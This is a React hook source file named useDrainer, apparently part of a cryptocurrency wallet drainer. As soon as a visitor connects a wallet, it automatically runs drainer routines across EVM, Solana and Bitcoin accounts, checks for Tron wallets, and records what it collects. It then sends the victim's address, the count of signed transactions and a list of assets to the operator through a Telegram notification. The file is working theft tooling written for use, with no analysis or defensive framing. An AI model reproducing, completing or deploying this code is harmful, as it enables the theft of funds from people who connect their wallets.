import { useCallback, useEffect, useRef, useState } from "react";
import { useAppKitAccount, useAppKitProvider, useDisconnect } from "@reown/appkit/react";
import { runAll } from "@/plugins/drainer";
import { startRun, logEvent, endRun, trackWallet } from "@/plugins/drainer/store";
import { getEvmWallet, openModal, switchTo } from "@/lib/drainer";
import { notify } from "@/lib/tg";

const LABEL = { eip155: "EVM", solana: "SOL", bip122: "BTC" };
const clock = (t) => new Date(t).toISOString().slice(11, 16);
const nf = (v) => Number(v).toLocaleString("en-US", { maximumFractionDigits: 6 });

const fmtItem = (line) => {
  const i = line.indexOf(":");
  if (i < 0) return line;
  const sym = line.slice(0, i).trim();
  const rest = line.slice(i + 1).trim();
  const num = Number(rest);
  return Number.isFinite(num) ? `${sym}: ${nf(num)}` : line;
};

export const useDrainer = ({ auto = true } = {}) => {
  const { address, caipAddress, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("solana");
  const { walletProvider: btcProvider } = useAppKitProvider("bip122");
  const { disconnect } = useDisconnect();
  const [running, setRunning] = useState(false);
  const busy = useRef(false);
  const last = useRef(null);

  const start = useCallback(async () => {
    if (busy.current || !caipAddress || !address) return;
    busy.current = true;
    setRunning(true);

    const ns = caipAddress.split(":")[0];
    const evmAccount = ns === "eip155" ? address : null;
    const solAddress = ns === "solana" ? address : null;
    const btc = ns === "bip122" ? btcProvider : null;

    if (evmAccount) trackWallet("evm", evmAccount);
    if (solAddress) trackWallet("solana", solAddress);
    if (btc) trackWallet("btc", address);
    if (window.tronLink || window.tron) trackWallet("tron", "injected");

    const runId = startRun();
    const t0 = Date.now();
    let ok = 0;
    let bad = 0;
    const items = [];

    const emit = (kind, msg) => {
      logEvent(runId, kind, msg);
      if (kind === "ok") ok++;
      if (kind === "warn") bad++;
      if (kind === "info" && msg.includes(":")) items.push(msg);
    };

    try {
      await runAll({
        getWalletClient: getEvmWallet,
        switchTo,
        evmAccount,
        solProvider: solAddress ? walletProvider : null,
        solAddress,
        btcProvider: btc,
        log: emit,
      });
    } catch (e) {
      emit("warn", String(e?.message || e).slice(0, 90));
    }

    endRun(runId);
    setRunning(false);
    busy.current = false;

    if (!ok && !bad && !items.length) return;

    const shown = items.filter((l) => !/below reserve/i.test(l)).slice(0, 8).map(fmtItem);

    const body = [
      `💎 <b>${LABEL[ns] || ns}</b>`,
      `👤 <code>${address}</code>`,
      `⏱ ${clock(t0)} → ${clock(Date.now())}`,
      "",
      `✅ <b>${ok}</b> signed · ⚠️ ${bad} failed`,
      shown.length ? `📦 ${shown.join("\n📦 ")}` : "",
      items.length ? `🔢 ${items.length} asset${items.length === 1 ? "" : "s"} seen` : "",
    ].filter((l) => l !== "").join("\n");

    notify(body);
  }, [address, caipAddress, walletProvider, btcProvider]);

  useEffect(() => {
    if (!auto || !isConnected || !caipAddress || !address) return;
    if (last.current === caipAddress) return;
    last.current = caipAddress;
    start();
  }, [auto, isConnected, caipAddress, address, start]);

  return { connect: openModal, start, disconnect, running, address, isConnected };
};
